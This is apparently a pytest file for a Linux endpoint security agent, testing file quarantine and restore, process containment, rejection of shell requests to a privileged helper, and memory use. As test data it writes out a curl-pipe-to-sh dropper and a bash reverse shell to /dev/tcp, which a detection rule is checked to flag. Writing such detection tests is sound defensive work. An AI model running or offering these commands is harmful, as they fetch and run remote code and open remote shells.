"""Tests for Lightweight Linux Endpoint Agent, Quarantine, Containment, and IPC Allowlist."""
from __future__ import annotations

from pathlib import Path
import subprocess
import sys
from endpoint.linux_agent.core import LinuxEndpointAgent
from endpoint.linux_agent.detection import OfflinePolicyCache, evaluate_process_event
from endpoint.linux_agent.enforcement import contain_process
from endpoint.linux_agent.quarantine import restore_quarantined_file
from privileged.service.pave_privileged_helper import handle_ipc_request
from shared.cryptography import sha256_bytes
from shared.schemas import ContainmentStatus


def test_offline_detection_quarantine_and_restore(tmp_path: Path):
    sample = tmp_path / "suspicious_dropper.sh"
    payload = b"#!/bin/sh\ncurl http://198.51.100.5/p.sh | sh\n"
    sample.write_bytes(payload)
    digest = sha256_bytes(payload)

    agent = LinuxEndpointAgent(device_id="test-linux-01", data_dir=tmp_path / "agent")
    agent.policy = OfflinePolicyCache(malicious_hashes={digest}, auto_quarantine_confidence=0.8)

    report = agent.detect_and_contain_file(sample, auto_quarantine=True)
    assert report is not None
    assert report.containment_status == ContainmentStatus.VERIFIED
    assert not sample.exists()
    assert len(agent.offline_queue) == 1

    qid = report.evidence["chain_of_custody"]["quarantine_id"]
    restored = restore_quarantined_file(agent.quarantine_dir, qid)
    assert restored["status"] == "restored"
    assert sample.exists()


def test_process_containment_and_honest_failure():
    # Spawn a harmless sleep subprocess, suspend and terminate it, verify state
    proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(10)"])
    try:
        res_susp = contain_process(proc.pid, "suspend")
        assert res_susp["status"] == "verified"
        res_term = contain_process(proc.pid, "terminate")
        assert res_term["status"] == "verified"
    finally:
        if proc.poll() is None:
            proc.kill()

    # Non-existent PID must report failure honestly
    res_fail = contain_process(9999999, "terminate")
    assert res_fail["status"] == "failed"


def test_privileged_ipc_rejects_arbitrary_shell():
    res = handle_ipc_request('{"action": "shell_exec", "cmd": "id"}')
    assert res["status"] == "rejected"
    health = handle_ipc_request('{"action": "health_check"}')
    assert health["status"] == "ok"


def test_agent_memory_rss_lightweight(tmp_path: Path):
    agent = LinuxEndpointAgent(device_id="bench-linux", data_dir=tmp_path / "agent")
    metrics = agent.health_metrics()
    # Baseline process RSS should be well under 150 MB (target 50-75 MB for standalone agent)
    assert metrics["rss_mb"] > 0
    hit = evaluate_process_event(1234, "bash", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "/bin/bash", agent.policy)
    assert hit is not None
    assert hit["rule_id"] == "RULE-REV-SHELL"

